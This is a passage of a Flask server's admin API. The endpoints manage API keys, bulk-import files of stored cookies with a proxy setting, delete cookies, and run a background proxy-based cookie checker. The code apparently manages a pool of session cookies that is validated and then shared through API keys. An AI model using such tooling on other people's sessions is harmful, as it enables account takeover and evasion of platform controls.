    if not ident: return jsonify({"ok": False, "error": "invalid or revoked api key"}), 401
    return jsonify({"ok": True, **pool_stats()})

def verify_admin_pass(): return request.headers.get("X-Admin-Pass") == PANEL_PASS

@app.route("/api/admin/verify", methods=["GET"])
def admin_verify():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    return jsonify({"ok": True})

@app.route("/api/admin/keys", methods=["GET", "POST"])
def admin_keys():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    if request.method == "GET": return jsonify(list_api_keys())
    data = request.get_json(silent=True) or {}
    raw, meta = create_api_key(label=data.get("label", "new-key"))
    return jsonify({"ok": True, "raw": raw, **meta})

@app.route("/api/admin/keys/revoke", methods=["POST"])
def admin_revoke_key():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    revoke_api_key((request.get_json(silent=True) or {}).get("id"))
    return jsonify({"ok": True})

@app.route("/api/admin/cookies", methods=["GET"])
def admin_cookies():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    return jsonify(list_cookies(include_dead=True))

@app.route("/api/admin/cookies/delete", methods=["POST"])
def admin_delete_cookie():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    hard_delete((request.get_json(silent=True) or {}).get("id"))
    return jsonify({"ok": True})

@app.route("/api/admin/delete_all", methods=["POST"])
def admin_delete_all():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    bulk_delete_all()
    return jsonify({"ok": True})

@app.route("/api/admin/bulk", methods=["POST"])
def admin_bulk():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    proxy_input = request.form.get("proxy", "")
    texts = []
    for fs in request.files.getlist("files"):
        if not fs or not fs.filename: continue
        try: texts.append(fs.read().decode("utf-8", errors="replace"))
        except Exception: pass
    blob = (request.form.get("blob") or "").strip()
    if blob: texts.append(blob)
    if not texts: return jsonify({"ok": False, "error": "no files"}), 400
    if import_state["running"]:
        return jsonify({"ok": False, "error": "Importer already running"}), 400
    threading.Thread(target=run_importer, args=(texts, proxy_input), daemon=True, name="importer-worker").start()
    return jsonify({"ok": True, "mode": "background"})

@app.route("/api/admin/importer/status", methods=["GET"])
def admin_importer_status():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    _load_state("importer", import_state)
    if import_state["running"] and not _thread_alive("importer-worker"):
        import_state["running"] = False; _save_state("importer", import_state)
    return jsonify(import_state)

@app.route("/api/admin/checker/start", methods=["POST"])
def admin_start_checker():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    if checker_state["running"]:
        return jsonify({"ok": False, "error": "Already running"}), 400
    proxies = (request.get_json(silent=True) or {}).get("proxies", "")
    threading.Thread(target=run_checker, args=(proxies,), daemon=True, name="checker-worker").start()
    return jsonify({"ok": True})

@app.route("/api/admin/checker/status", methods=["GET"])
def admin_checker_status():
    if not verify_admin_pass(): return jsonify({"ok": False}), 401
    _load_state("checker", checker_state)
    if checker_state["running"] and not _thread_alive("checker-worker"):
        checker_state["running"] = False; _save_state("checker", checker_state)
    return jsonify(checker_state)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT, debug=False)
